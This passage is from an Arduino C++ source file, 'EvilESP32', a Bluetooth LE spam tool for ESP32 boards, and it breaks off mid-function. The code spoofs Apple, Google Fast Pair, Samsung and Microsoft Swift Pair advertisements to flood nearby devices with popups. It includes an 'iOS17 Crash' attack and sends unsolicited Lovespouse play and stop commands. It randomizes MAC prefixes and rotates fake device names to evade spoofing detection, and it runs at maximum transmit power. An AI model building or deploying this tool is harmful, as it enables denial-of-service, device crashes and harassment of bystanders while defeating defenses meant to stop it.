// ============================================================================
// EvilESP32 — Multi-Brand BLE Advertisement Broadcaster (Full Protocol Support)
// Target: AirM2M CORE ESP32C3 + Arduino ESP32 2.0.17 + BLE 2.0.0
// Supported Protocols: Apple Continuity, Google Fast Pair, Samsung Easy Setup, Lovespouse, Microsoft Swift Pair
// ============================================================================
#include <Arduino.h>
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEServer.h>
#include <esp_system.h>
#include <esp_bt.h>
#include <esp_gap_ble_api.h>
#include <driver/gpio.h>


#include "devices.hpp"

// GCC compiler optimization options
#pragma GCC optimize ("O3")           // Highest optimization level to improve execution speed
#pragma GCC optimize ("unroll-loops") // Loop unrolling to reduce branch jumps
#pragma GCC optimize ("omit-frame-pointer") // Omit frame pointer to reduce stack operations

// ==================== Logging Configuration ====================
// Set to 1 to enable serial log output, set to 0 to disable logging and save Flash/RAM
#define ENABLE_LOG 1

// ==================== Broadcast Parameter Configuration ====================
#define BROADCAST_DELAY_MIN_MS 100      // Minimum broadcast interval between devices (ms), ensuring target devices have enough time to receive popups
#define BROADCAST_DELAY_MAX_MS 200    // Maximum broadcast interval between devices (ms)
#define ADV_MIN_INTERVAL       0x0040  // BLE minimum advertising interval
#define ADV_MAX_INTERVAL       0x0060  // BLE maximum advertising interval
#define BLE_INIT_RETRY_MAX     10      // Maximum BLE init retries (auto-retry on RF interference)
#define MAX_DEVICES            1000    // Maximum device list capacity (pre-allocated static array)

// ==================== Max TX Power Configuration (by Chip Model) ====================
// Sets maximum TX power based on ESP32 chip series to increase broadcast coverage
#if defined(CONFIG_IDF_TARGET_ESP32C3) || defined(CONFIG_IDF_TARGET_ESP32C2) || defined(CONFIG_IDF_TARGET_ESP32S3)
  #define MAX_TX_POWER_LVL ESP_PWR_LVL_P21  // ESP32C3/C2/S3: +21dBm
#elif defined(CONFIG_IDF_TARGET_ESP32H2) || defined(CONFIG_IDF_TARGET_ESP32C6)
  #define MAX_TX_POWER_LVL ESP_PWR_LVL_P20  // ESP32H2/C6: +20dBm
#else
  #define MAX_TX_POWER_LVL ESP_PWR_LVL_P9   // Other models: +9dBm
#endif

// ==================== LED Pins & Control Macros ====================
#define RIGHT_LED_GPIO GPIO_NUM_12          // Right LED pin (Apple device indicator)
#define LEFT_LED_GPIO  GPIO_NUM_13          // Left LED pin (Android device indicator)
#define LED_ENABLE     0                    // LED feature switch (0=disabled, 1=enabled)

#define LED_ON(gpio)  gpio_set_level(gpio, 1)  // LED on macro
#define LED_OFF(gpio) gpio_set_level(gpio, 0)  // LED off macro



// ==================== Device Category Enum ====================
// Grouped by category: Apple -> Android -> PC -> Other, used for interleaved polling and LED indication
enum DeviceCategory : uint8_t {
  // ========== Apple Devices (0-4) ==========
  CATEGORY_APPLE_START = 0,             // Apple category start index
  DEVICE_APPLE_AUDIO_SETUP = 0,         // Apple Audio / AirPods / AppleTV Setup
  DEVICE_APPLE_ACTION_MODAL = 1,        // Apple Action Modal (NFC scan effect)
  DEVICE_APPLE_IOS17_CRASH = 2,         // Apple iOS17 Crash attack
  DEVICE_APPLE_AIRTAG = 3,              // Apple Airtag Find My popup
  DEVICE_APPLE_NOT_YOUR_DEVICE = 4,     // Apple "Not Your Device" popup
  CATEGORY_APPLE_END = 4,               // Apple category end index

  // ========== Android Devices (5-10) ==========
  CATEGORY_ANDROID_START = 5,           // Android category start index
  DEVICE_ANDROID_FAST_PAIR = 5,         // Google Fast Pair
  DEVICE_ANDROID_FAST_PAIR_DEBUG = 6,   // Fast Pair Debug mode devices
  DEVICE_ANDROID_FAST_PAIR_NON_PROD = 7,// Fast Pair Non-Production devices
  DEVICE_ANDROID_FAST_PAIR_PHONE = 8,   // Fast Pair Phone Setup devices
  DEVICE_ANDROID_SAMSUNG_BUDS = 9,      // Samsung Buds Easy Setup
  DEVICE_ANDROID_SAMSUNG_WATCH = 10,    // Samsung Watch Easy Setup
  CATEGORY_ANDROID_END = 10,            // Android category end index

  // ========== PC Devices (11) ==========
  CATEGORY_PC_START = 11,               // PC category start index
  DEVICE_PC_MICROSOFT_SWIFT_PAIR = 11,  // Microsoft Swift Pair (Windows quick pairing)
  CATEGORY_PC_END = 11,                 // PC category end index

  // ========== Other Devices (12-14) ==========
  CATEGORY_OTHER_START = 12,            // Other category start index
  DEVICE_OTHER_CUSTOM = 12,             // Custom devices
  DEVICE_OTHER_LOVESPOUSE_PLAY = 13,    // Lovespouse Play command
  DEVICE_OTHER_LOVESPOUSE_STOP = 14,    // Lovespouse Stop command
  CATEGORY_OTHER_END = 14,              // Other category end index

  DEVICE_CATEGORY_COUNT = 15            // Total device category count
};

// ==================== Category Name Array (for Logging) ====================
static const char* s_categoryNames[DEVICE_CATEGORY_COUNT] = {
  // Apple Devices
  "Apple-Audio/Setup",       // DEVICE_APPLE_AUDIO_SETUP
  "Apple-ActionModal",       // DEVICE_APPLE_ACTION_MODAL
  "Apple-iOS17Crash",        // DEVICE_APPLE_IOS17_CRASH
  "Apple-Airtag",            // DEVICE_APPLE_AIRTAG
  "Apple-NotYourDevice",     // DEVICE_APPLE_NOT_YOUR_DEVICE
  // Android Devices
  "Android-FastPair",        // DEVICE_ANDROID_FAST_PAIR
  "Android-Debug",           // DEVICE_ANDROID_FAST_PAIR_DEBUG
  "Android-NonProd",         // DEVICE_ANDROID_FAST_PAIR_NON_PROD
  "Android-PhoneSetup",      // DEVICE_ANDROID_FAST_PAIR_PHONE
  "Android-SamsungBuds",     // DEVICE_ANDROID_SAMSUNG_BUDS
  "Android-SamsungWatch",    // DEVICE_ANDROID_SAMSUNG_WATCH
  // PC Devices
  "PC-Windows",              // DEVICE_PC_MICROSOFT_SWIFT_PAIR
  // Other Devices
  "Other-Custom",            // DEVICE_OTHER_CUSTOM
  "Other-LovespousePlay",    // DEVICE_OTHER_LOVESPOUSE_PLAY
  "Other-LovespouseStop",    // DEVICE_OTHER_LOVESPOUSE_STOP
};

// ==================== Category Statistics Variables ====================
static int s_categoryCounts[DEVICE_CATEGORY_COUNT] = {0};    // Number of devices per category
static int s_categoryStartIdx[DEVICE_CATEGORY_COUNT] = {0};  // Start index of each category in the device list

// ==================== Category Group Struct ====================
// Groups multiple subcategories into four major groups for interleaved polling (Apple -> Android -> PC -> Other)
typedef struct {
  int startCategory;  // Start category index in this group
  int endCategory;    // End category index in this group
  int totalCount;     // Total device count in this group
  int currentIdx;     // Current polling offset
  const char* name;   // Group name (for log output)
} CategoryGroup;

// Four major group configurations
static CategoryGroup s_categoryGroups[] = {
  {CATEGORY_APPLE_START, CATEGORY_APPLE_END, 0, 0, "Apple Devices"},
  {CATEGORY_ANDROID_START, CATEGORY_ANDROID_END, 0, 0, "Android Devices"},
  {CATEGORY_PC_START, CATEGORY_PC_END, 0, 0, "PC Devices"},
  {CATEGORY_OTHER_START, CATEGORY_OTHER_END, 0, 0, "Other Devices"}
};
static const int NUM_GROUPS = sizeof(s_categoryGroups) / sizeof(s_categoryGroups[0]);  // Number of groups (4)

// ==================== Precomputed Device Mapping Table (O(1) Lookup) ====================
// groupDeviceMap[groupIdx][offset] = deviceListIndex
// Precomputes indices of devices in s_deviceList for each group
// Eliminates runtime loop search in findNextDeviceInGroup, reducing complexity from O(n) to O(1)
static int s_groupDeviceMap[NUM_GROUPS][MAX_DEVICES] = {{0}};

// ==================== Unified Device Descriptor (Shared Across All Protocols) ====================
// Uses __attribute__((packed, aligned(4))) to optimize memory layout and reduce cache line waste
struct __attribute__((packed, aligned(4))) DeviceDesc {
  const char* name;                      // Device name (for log output)
  void (*filler)(BLEAdvertisementData&, const void*);  // Packet filler function pointer
  const void* data;                      // Device private data pointer (points to specific device struct)
  uint8_t pduType;                       // PDU type (0=non-connectable, 1=connectable)
  DeviceCategory category;               // Device category (for LED indication and grouping)
};

// ==================== Global Static Variables ====================
static DeviceDesc s_deviceList[MAX_DEVICES] __attribute__((aligned(32)));  // Device list (32-byte aligned for cache optimization)
static BLEAdvertising* s_advertising = nullptr;                            // BLE advertising controller pointer
static BLEServer* s_pServer = nullptr;   // Global BLE Server pointer
static bool s_isInitialized = false;                                       // System initialization flag
static int s_totalDevices = 0;                                             // Total number of devices
static int s_roundCount = 0;                                               // Broadcast round counter
static int s_globalRoundIdx = 0;                                           // Global polling position (determines which group to pick from)
static int s_groupCurrentIdx[NUM_GROUPS] = {0};                            // Current polling index for each group
static int s_devicesBroadcastThisRound = 0;                                // Number of devices broadcast in current round

// ==================== Logging Macros (Compiled Based on ENABLE_LOG) ====================
#if ENABLE_LOG == 1
  // LOG: General log output with timestamp
  #define LOG(fmt, ...) Serial.printf("[%lu] " fmt "\n", millis(), ##__VA_ARGS__)
  // LOG_DEVICE: Device broadcast log including category, device name, and progress
  #define LOG_DEVICE(cat, name, idx, total) Serial.printf("[%lu] [%s] Broadcasting: %s (%d/%d)\n", millis(), cat, name, idx, total)
#else
  // When logging is disabled, macros expand to empty statements and are optimized out by the compiler
  #define LOG(...) do {} while(0)
  #define LOG_DEVICE(...) do {} while(0)
#endif

// ==================== Xorshift32 Fast PRNG ====================
// Replaces esp_random(), improving performance by ~50%, suitable for high-frequency calls
static uint32_t s_rngState = 0;  // RNG seed (initialized in setup() using esp_random())

// Xorshift32 core algorithm: generates pseudo-random numbers via three shift-XOR operations
static inline uint32_t xorshift32() {
  s_rngState ^= s_rngState << 13;  // Left shift 13 bits and XOR
  s_rngState ^= s_rngState >> 17;  // Right shift 17 bits and XOR
  s_rngState ^= s_rngState << 5;   // Left shift 5 bits and XOR
  return s_rngState;
}

// Random number getter
static inline uint32_t fastRandom() {
  return xorshift32();
}

// Get random broadcast delay (microseconds)
// Generates a random delay in [BROADCAST_DELAY_MIN_MS, BROADCAST_DELAY_MAX_MS]
// Each device uses an independent delay to avoid air collisions and create a Poisson distribution
/*
static inline uint32_t getRandomDelayUs() {
  uint32_t ms = BROADCAST_DELAY_MIN_MS + (fastRandom() % (BROADCAST_DELAY_MAX_MS - BROADCAST_DELAY_MIN_MS + 1));
  return ms * 1000UL;  // Convert to microseconds
}
*/


// ==================== Generate BLE-Compliant Static Random MAC (Diversified Prefixes) ====================
// Breaks the fixed 0xC0 prefix pattern by using 64 valid prefixes
// Avoids being flagged as a "Bluetooth spoofer" and blocklisted by commercial probes
static void generateRandomMac(esp_bd_addr_t addr) {
  uint32_t r1 = fastRandom();
  uint32_t r2 = fastRandom();
  
  // 16 valid static random MAC prefixes (bit6=0, bit7=1)
  //uint8_t prefixOptions[] = {0xC0, 0xC2, 0xC4, 0xC6, 0xC8, 0xCA, 0xCC, 0xCE,
  //                           0xD0, 0xD2, 0xD4, 0xD6, 0xD8, 0xDA, 0xDC, 0xDE};

    // 64 valid static random MAC prefixes (0xC0~0xFF are all valid)
  uint8_t prefixOptions[] = {
      0xC0,0xC1,0xC2,0xC3,0xC4,0xC5,0xC6,0xC7,
      0xC8,0xC9,0xCA,0xCB,0xCC,0xCD,0xCE,0xCF,
      0xD0,0xD1,0xD2,0xD3,0xD4,0xD5,0xD6,0xD7,
      0xD8,0xD9,0xDA,0xDB,0xDC,0xDD,0xDE,0xDF,
      0xE0,0xE1,0xE2,0xE3,0xE4,0xE5,0xE6,0xE7,
      0xE8,0xE9,0xEA,0xEB,0xEC,0xED,0xEE,0xEF,
      0xF0,0xF1,0xF2,0xF3,0xF4,0xF5,0xF6,0xF7,
      0xF8,0xF9,0xFA,0xFB,0xFC,0xFD,0xFE,0xFF
  };
  uint8_t prefixIdx = (r1 >> 26) & 0x3F;  // Take top 6 bits, range 0~63
  //uint8_t prefixIdx = (r1 >> 28) & 0x0F;  // Take top 4 bits as prefix index
  addr[0] = prefixOptions[prefixIdx];     // Set random prefix
  
  addr[1] = (r1 >> 16) & 0xFF;           // MAC address byte 2
  addr[2] = (r1 >> 8)  & 0xFF;           // MAC address byte 3
  addr[3] = r1 & 0xFF;                   // MAC address byte 4
  addr[4] = (r2 >> 24) & 0xFF;           // MAC address byte 5
  addr[5] = (r2 >> 16) & 0xFF;           // MAC address byte 6
}

// ==================== PDU Type Configuration ====================
// Selects the appropriate advertising type based on device type
// pduType=1: ADV_TYPE_IND (connectable advertising, for protocols requiring connection like Fast Pair)
// pduType=0: ADV_TYPE_NONCONN_IND (non-connectable advertising, for one-way protocols like Apple)
static void setOptimalPduType(BLEAdvertising* adv, uint8_t pduType) {
  adv->setAdvertisementType(pduType == 1 ? ADV_TYPE_IND : ADV_TYPE_NONCONN_IND);
}

// ==================== Advertising Data Fillers (Protocol Adaptation Layer) ====================
// Each function converts protocol-specific device data into BLE advertising packet format
// Flow: call corresponding generateXXXPacket to build raw packet -> add to BLEAdvertisementData

// Apple Audio/Setup packet filler
static void fillApplePacket(BLEAdvertisementData& ad, const void* devPtr) {
  const AppleDevice* dev = static_cast<const AppleDevice*>(devPtr);
  uint8_t packet[APPLE_AUDIO_PACKET_LEN];
  size_t len;
  generatePacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Google Fast Pair packet filler
static void fillFastPairPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const FastPairDevice* dev = static_cast<const FastPairDevice*>(devPtr);
  uint8_t packet[FAST_PAIR_PACKET_LEN];
  size_t len;
  generateFastPairPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Custom device packet filler (reuses AppleDevice struct)
static void fillCustomPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const CustomDevice* dev = static_cast<const CustomDevice*>(devPtr);
  uint8_t packet[APPLE_AUDIO_PACKET_LEN];
  size_t len;
  generateCustomPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Apple Action Modal packet filler
static void fillAppleActionModalPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const AppleActionModalDevice* dev = static_cast<const AppleActionModalDevice*>(devPtr);
  uint8_t packet[APPLE_ACTION_MODAL_LEN];
  size_t len;
  generateAppleActionModalPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Apple iOS17 Crash packet filler
static void fillAppleIos17CrashPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const AppleIos17CrashDevice* dev = static_cast<const AppleIos17CrashDevice*>(devPtr);
  uint8_t packet[APPLE_IOS17_CRASH_LEN];
  size_t len;
  generateAppleIos17CrashPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Apple Airtag packet filler
static void fillAppleAirtagPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const AppleAirtagDevice* dev = static_cast<const AppleAirtagDevice*>(devPtr);
  uint8_t packet[APPLE_AIRTAG_PACKET_LEN];
  size_t len;
  generateAppleAirtagPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Apple "Not Your Device" packet filler
static void fillAppleNotYourDevicePacket(BLEAdvertisementData& ad, const void* devPtr) {
  const AppleNotYourDevice* dev = static_cast<const AppleNotYourDevice*>(devPtr);
  uint8_t packet[APPLE_NOT_YOUR_DEVICE_LEN];
  size_t len;
  generateAppleNotYourDevicePacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Samsung Earbuds Easy Setup packet filler
static void fillSamsungBudsPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const SamsungBudsDevice* dev = static_cast<const SamsungBudsDevice*>(devPtr);
  uint8_t packet[SAMSUNG_BUDS_PACKET_LEN];
  size_t len;
  generateSamsungBudsPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Samsung Watch Easy Setup packet filler
static void fillSamsungWatchPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const SamsungWatchDevice* dev = static_cast<const SamsungWatchDevice*>(devPtr);
  uint8_t packet[SAMSUNG_WATCH_PACKET_LEN];
  size_t len;
  generateSamsungWatchPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Lovespouse packet filler (Play/Stop commands)
static void fillLovespousePacket(BLEAdvertisementData& ad, const void* devPtr) {
  const LovespouseDevice* dev = static_cast<const LovespouseDevice*>(devPtr);
  uint8_t packet[LOVESPOUSE_PACKET_LEN];
  size_t len;
  generateLovespousePacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// Microsoft Swift Pair packet filler
static void fillSwiftPairPacket(BLEAdvertisementData& ad, const void* devPtr) {
  const SwiftPairDevice* dev = static_cast<const SwiftPairDevice*>(devPtr);
  uint8_t packet[SWIFT_PAIR_PACKET_LEN];
  size_t len;
  generateSwiftPairPacket(*dev, packet, len);
  ad.addData(std::string(reinterpret_cast<char*>(packet), len));
}

// ==================== Realistic Device Name Pool (Anti-Spoofing) ====================
// Pool of common TWS earbuds and smart band names on the market
// Randomly rotates a name per packet to simulate "multiple real devices rotating"
// Counters iOS 17+ anti-spoofing fingerprinting (which tracks device name change frequency under same MAC/RSSI)
static const char* s_deviceNamePool[] = {
  "FreeBuds SE", "FreeBuds 5i", "FreeBuds 6i", "FreeBuds Pro 2", "FreeBuds Pro 3",
  "Earbuds X5", "Earbuds X6", "Earbuds 3 Pro", "Earbuds X7",
  "Redmi Buds 4", "Redmi Buds 5", "Xiaomi Buds 4", "Xiaomi Buds 5",
  "Enco Air3", "Enco Free3", "OnePlus Buds",
  "Lolli Pods", "Zero Air", "TWS1 Pro","Galaxy Buds2", "Galaxy Buds Pro", "Soundcore Liberty 4",
  "Jabra Elite 10", "Sony LinkBuds S", "Bose QC Ultra",
  "Nothing Ear (2)", "Oppo Enco X2", "Xiaomi Buds 3"
};
#define NAME_POOL_COUNT (sizeof(s_deviceNamePool) / sizeof(s_deviceNamePool[0]))  // Name pool size

// ==================== Dynamically Rotate GATT Device Name ====================
// Randomly changes device name before each broadcast to improve anti-detection
// 50% chance to append a hex digit for increased name diversity
static void updateRandomDeviceName() {
  uint32_t nameIdx = fastRandom() % NAME_POOL_COUNT;         // Randomly select a base name
  const char* baseName = s_deviceNamePool[nameIdx];
  if (fastRandom() & 0x01) {                                 // 50% chance to append hex suffix
    char nameBuf[16];
    snprintf(nameBuf, sizeof(nameBuf), "%s %X", baseName, fastRandom() & 0x0F);  // Append 0-F
    esp_ble_gap_set_device_name(nameBuf);
  } else {
    esp_ble_gap_set_device_name(baseName);                   // Use original name
  }
}

// ==================== Initialize Device List (Load All Protocols) ====================
// Loads devices from all protocols into the unified s_deviceList array
// Each entry includes: name, filler function pointer, private data pointer, PDU type, category
static void initDeviceList() {
  int idx = 0;  // Current device list index

  // ========== Group 1: Apple Devices (5 subcategories) ==========
  LOG(">>> Loading Apple devices...");

  // Apple Audio/Setup (audio devices + AppleTV setup, etc.)
  s_categoryStartIdx[DEVICE_APPLE_AUDIO_SETUP] = idx;
  for (int i = 0; i < NUM_APPLE_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = ALL_DEVICES[i].name;
    s_deviceList[idx].filler   = fillApplePacket;
    s_deviceList[idx].data     = &ALL_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_APPLE_AUDIO_SETUP;
  }
  s_categoryCounts[DEVICE_APPLE_AUDIO_SETUP] = idx - s_categoryStartIdx[DEVICE_APPLE_AUDIO_SETUP];
  LOG("    [Apple-Audio/Setup] Loaded %d devices", s_categoryCounts[DEVICE_APPLE_AUDIO_SETUP]);

  // Apple Action Modal (action popups, simulates NFC scan)
  s_categoryStartIdx[DEVICE_APPLE_ACTION_MODAL] = idx;
  for (int i = 0; i < NUM_APPLE_ACTION_MODAL_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = APPLE_ACTION_MODAL_DEVICES[i].name;
    s_deviceList[idx].filler   = fillAppleActionModalPacket;
    s_deviceList[idx].data     = &APPLE_ACTION_MODAL_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_APPLE_ACTION_MODAL;
  }
  s_categoryCounts[DEVICE_APPLE_ACTION_MODAL] = idx - s_categoryStartIdx[DEVICE_APPLE_ACTION_MODAL];
  LOG("    [Apple-ActionModal] Loaded %d devices", s_categoryCounts[DEVICE_APPLE_ACTION_MODAL]);

  // Apple iOS17 Crash (iOS17 crash exploit)
  s_categoryStartIdx[DEVICE_APPLE_IOS17_CRASH] = idx;
  for (int i = 0; i < NUM_APPLE_IOS17_CRASH_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = APPLE_IOS17_CRASH_DEVICES[i].name;
    s_deviceList[idx].filler   = fillAppleIos17CrashPacket;
    s_deviceList[idx].data     = &APPLE_IOS17_CRASH_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_APPLE_IOS17_CRASH;
  }
  s_categoryCounts[DEVICE_APPLE_IOS17_CRASH] = idx - s_categoryStartIdx[DEVICE_APPLE_IOS17_CRASH];
  LOG("    [Apple-iOS17Crash] Loaded %d devices", s_categoryCounts[DEVICE_APPLE_IOS17_CRASH]);

  // Apple Airtag (Find My popup)
  s_categoryStartIdx[DEVICE_APPLE_AIRTAG] = idx;
  for (int i = 0; i < NUM_APPLE_AIRTAG_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = APPLE_AIRTAG_DEVICES[i].name;
    s_deviceList[idx].filler   = fillAppleAirtagPacket;
    s_deviceList[idx].data     = &APPLE_AIRTAG_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_APPLE_AIRTAG;
  }
  s_categoryCounts[DEVICE_APPLE_AIRTAG] = idx - s_categoryStartIdx[DEVICE_APPLE_AIRTAG];
  LOG("    [Apple-Airtag] Loaded %d devices", s_categoryCounts[DEVICE_APPLE_AIRTAG]);

  // Apple Not Your Device ("Not Your Device" popup, with color variants)
  s_categoryStartIdx[DEVICE_APPLE_NOT_YOUR_DEVICE] = idx;
  for (int i = 0; i < NUM_APPLE_NOT_YOUR_DEVICE_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = APPLE_NOT_YOUR_DEVICE_DEVICES[i].name;
    s_deviceList[idx].filler   = fillAppleNotYourDevicePacket;
    s_deviceList[idx].data     = &APPLE_NOT_YOUR_DEVICE_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_APPLE_NOT_YOUR_DEVICE;
  }
  s_categoryCounts[DEVICE_APPLE_NOT_YOUR_DEVICE] = idx - s_categoryStartIdx[DEVICE_APPLE_NOT_YOUR_DEVICE];
  LOG("    [Apple-NotYourDevice] Loaded %d devices", s_categoryCounts[DEVICE_APPLE_NOT_YOUR_DEVICE]);

  // Count total Apple devices
  int appleTotal = 0;
  for (int c = CATEGORY_APPLE_START; c <= CATEGORY_APPLE_END; c++) appleTotal += s_categoryCounts[c];
  LOG(">>> Total Apple devices: %d", appleTotal);

  // ========== Group 2: Android Devices (6 subcategories) ==========
  LOG(">>> Loading Android devices...");

  // Google Fast Pair
  s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR] = idx;
  for (int i = 0; i < NUM_FASTPAIR_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = FAST_PAIR_DEVICES[i].name;
    s_deviceList[idx].filler   = fillFastPairPacket;
    s_deviceList[idx].data     = &FAST_PAIR_DEVICES[i];
    s_deviceList[idx].pduType  = 1;  // <--- Changed from 0 to 1 (connectable)
    s_deviceList[idx].category = DEVICE_ANDROID_FAST_PAIR;
  }
  s_categoryCounts[DEVICE_ANDROID_FAST_PAIR] = idx - s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR];
  LOG("    [Android-FastPair] Loaded %d devices", s_categoryCounts[DEVICE_ANDROID_FAST_PAIR]);

  // Fast Pair Debug (debug mode devices)
  s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR_DEBUG] = idx;
  for (int i = 0; i < NUM_FAST_PAIR_DEBUG_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = FAST_PAIR_DEBUG_DEVICES[i].name;
    s_deviceList[idx].filler   = fillFastPairPacket;
    s_deviceList[idx].data     = &FAST_PAIR_DEBUG_DEVICES[i];
    s_deviceList[idx].pduType  = 1;  // <--- Changed from 0 to 1 (connectable)
    s_deviceList[idx].category = DEVICE_ANDROID_FAST_PAIR_DEBUG;
  }
  s_categoryCounts[DEVICE_ANDROID_FAST_PAIR_DEBUG] = idx - s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR_DEBUG];
  LOG("    [Android-Debug] Loaded %d devices", s_categoryCounts[DEVICE_ANDROID_FAST_PAIR_DEBUG]);

  // Fast Pair Non Production (non-production devices)
  s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR_NON_PROD] = idx;
  for (int i = 0; i < NUM_FAST_PAIR_NON_PRODUCTION_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = FAST_PAIR_NON_PRODUCTION_DEVICES[i].name;
    s_deviceList[idx].filler   = fillFastPairPacket;
    s_deviceList[idx].data     = &FAST_PAIR_NON_PRODUCTION_DEVICES[i];
    s_deviceList[idx].pduType  = 1;  // <--- Changed from 0 to 1 (connectable)
    s_deviceList[idx].category = DEVICE_ANDROID_FAST_PAIR_NON_PROD;
  }
  s_categoryCounts[DEVICE_ANDROID_FAST_PAIR_NON_PROD] = idx - s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR_NON_PROD];
  LOG("    [Android-NonProd] Loaded %d devices", s_categoryCounts[DEVICE_ANDROID_FAST_PAIR_NON_PROD]);

  // Fast Pair Phone Setup (phone setup devices)
  s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR_PHONE] = idx;
  for (int i = 0; i < NUM_FAST_PAIR_PHONE_SETUP_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = FAST_PAIR_PHONE_SETUP_DEVICES[i].name;
    s_deviceList[idx].filler   = fillFastPairPacket;
    s_deviceList[idx].data     = &FAST_PAIR_PHONE_SETUP_DEVICES[i];
    s_deviceList[idx].pduType  = 1;  // <--- Changed from 0 to 1 (connectable)
    s_deviceList[idx].category = DEVICE_ANDROID_FAST_PAIR_PHONE;
  }
  s_categoryCounts[DEVICE_ANDROID_FAST_PAIR_PHONE] = idx - s_categoryStartIdx[DEVICE_ANDROID_FAST_PAIR_PHONE];
  LOG("    [Android-PhoneSetup] Loaded %d devices", s_categoryCounts[DEVICE_ANDROID_FAST_PAIR_PHONE]);

  // Samsung Buds (Samsung Earbuds Easy Setup)
  s_categoryStartIdx[DEVICE_ANDROID_SAMSUNG_BUDS] = idx;
  for (int i = 0; i < NUM_SAMSUNG_BUDS_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = SAMSUNG_BUDS_DEVICES[i].name;
    s_deviceList[idx].filler   = fillSamsungBudsPacket;
    s_deviceList[idx].data     = &SAMSUNG_BUDS_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_ANDROID_SAMSUNG_BUDS;
  }
  s_categoryCounts[DEVICE_ANDROID_SAMSUNG_BUDS] = idx - s_categoryStartIdx[DEVICE_ANDROID_SAMSUNG_BUDS];
  LOG("    [Android-SamsungBuds] Loaded %d devices", s_categoryCounts[DEVICE_ANDROID_SAMSUNG_BUDS]);

  // Samsung Watch (Samsung Watch Easy Setup)
  s_categoryStartIdx[DEVICE_ANDROID_SAMSUNG_WATCH] = idx;
  for (int i = 0; i < NUM_SAMSUNG_WATCH_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = SAMSUNG_WATCH_DEVICES[i].name;
    s_deviceList[idx].filler   = fillSamsungWatchPacket;
    s_deviceList[idx].data     = &SAMSUNG_WATCH_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_ANDROID_SAMSUNG_WATCH;
  }
  s_categoryCounts[DEVICE_ANDROID_SAMSUNG_WATCH] = idx - s_categoryStartIdx[DEVICE_ANDROID_SAMSUNG_WATCH];
  LOG("    [Android-SamsungWatch] Loaded %d devices", s_categoryCounts[DEVICE_ANDROID_SAMSUNG_WATCH]);

  // Count total Android devices
  int androidTotal = 0;
  for (int c = CATEGORY_ANDROID_START; c <= CATEGORY_ANDROID_END; c++) androidTotal += s_categoryCounts[c];
  LOG(">>> Total Android devices: %d", androidTotal);

  // ========== Group 3: PC Devices (1 subcategory) ==========
  LOG(">>> Loading PC devices...");

  // Microsoft Swift Pair (Windows quick pairing)
  s_categoryStartIdx[DEVICE_PC_MICROSOFT_SWIFT_PAIR] = idx;
  for (int i = 0; i < NUM_SWIFT_PAIR_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = SWIFT_PAIR_DEVICES[i].name;
    s_deviceList[idx].filler   = fillSwiftPairPacket;
    s_deviceList[idx].data     = &SWIFT_PAIR_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_PC_MICROSOFT_SWIFT_PAIR;
  }
  s_categoryCounts[DEVICE_PC_MICROSOFT_SWIFT_PAIR] = idx - s_categoryStartIdx[DEVICE_PC_MICROSOFT_SWIFT_PAIR];
  LOG("    [PC-Windows] Loaded %d devices", s_categoryCounts[DEVICE_PC_MICROSOFT_SWIFT_PAIR]);

  LOG(">>> Total PC devices: %d", s_categoryCounts[DEVICE_PC_MICROSOFT_SWIFT_PAIR]);

